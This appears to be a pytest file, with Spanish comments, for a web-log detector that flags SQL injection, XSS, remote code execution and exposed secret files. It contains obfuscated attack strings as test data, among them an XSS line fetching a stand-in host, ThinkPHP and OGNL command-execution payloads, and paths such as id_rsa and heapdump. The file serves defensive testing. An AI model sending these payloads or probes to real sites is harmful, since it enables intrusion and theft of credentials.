"""Ataques web disfrazados, archivos con secretos de más tipos y visitas normales que se les parecen."""

import time

import pytest

from logsentinel.webserver import analyze_web, normalize, parse_web_lines


def rules(request: str, status: int = 404, size: int = 512) -> set[str]:
    line = f'198.51.100.7 - - [15/Dec/2026:10:00:00 +0100] "GET {request} HTTP/1.1" {status} {size} "-" "Mozilla/5.0"'
    return {f.rule for f in analyze_web(list(parse_web_lines([line]))).findings}


@pytest.mark.parametrize(
    "request_, rule",
    [
        ("/?id=1/*!50000UNION*//*!50000SELECT*/1,2", "sqli"),
        ("/?id=1/*!UNION*/+/*!SELECT*/+1", "sqli"),
        ("/?id=1+union/*x*/select/*y*/1", "sqli"),
        ("/?id=1+union+distinct+select+1", "sqli"),
        ("/?id=1)+union(select+1)", "sqli"),
        ("/?id=1+and+extractvalue(1,concat(0x7e,version()))", "sqli"),
        ("/?id=1+and+updatexml(1,concat(0x7e,user()),1)", "sqli"),
        ("/?q=%22%3E%3Ciframe%20src=x%3E", "xss"),
        ("/?q=%3Cdetails%20open%20ontoggle=confirm(1)%3E", "xss"),
        ("/?q=%3Cinput%20autofocus%20onfocus=prompt(1)%3E", "xss"),
        ("/?u=javascript:confirm(document.cookie)", "xss"),
        ("/?u=javascript:fetch`//malo.example`", "xss"),
        ("/?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo", "rce"),
        ("/?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dx", "rce"),
        ("/%24%7B%40java.lang.Runtime%40getRuntime().exec(%22id%22)%7D/", "rce"),
    ],
)
def test_ataques_disfrazados(request_, rule):
    assert rule in rules(request_)


@pytest.mark.parametrize(
    "path",
    ["/wp-config.php.bak", "/wp-config.php~", "/config.php.old", "/actuator/env", "/actuator/heapdump", "/dump.sql",
     "/db.sql.gz", "/.npmrc", "/.docker/config.json", "/id_rsa"],
)  # fmt: skip
def test_un_archivo_con_secretos_entregado(path):
    assert "exposed_file" in rules(path, status=200)
    assert "exposed_file" not in rules(path, status=404)


@pytest.mark.parametrize(
    "request_",
    [
        "/?q=what+is+javascript:+a+guide",
        "/?q=javascript:%20la%20gu%C3%ADa",
        "/?q=union+europea+select",
        "/?q=la+union+(selecta)+de+vinos",
        "/?q=valor+de+extract+value",
        "/static/*/app.js",
        "/?filtro=a*/b*",
        "/?q=on+sale=1",
        "/docs/actuator",
        "/actuator/health",
        "/blog/wp-config-explicado",
        "/descargas/manual.sql.pdf",
        "/?q=iframe+de+youtube",
    ],
)
def test_visitas_normales(request_):
    assert rules(request_, status=200) == set()


@pytest.mark.parametrize("piece", ["/*", "/*!", "/*a", "*/", "<a ", "<a on", "javascript:", "union ", "${", "${lower:"])
def test_una_peticion_larguisima_no_lo_atasca(piece):
    start = time.perf_counter()
    rules("/?q=" + piece.replace(" ", "+") * (200_000 // len(piece)))
    assert time.perf_counter() - start < 5


def test_los_comentarios_de_sql_son_espacios():
    assert normalize("/?id=1/*!50000union*//*!50000select*/1/**/2") == "/?id=1 union select 1 2"
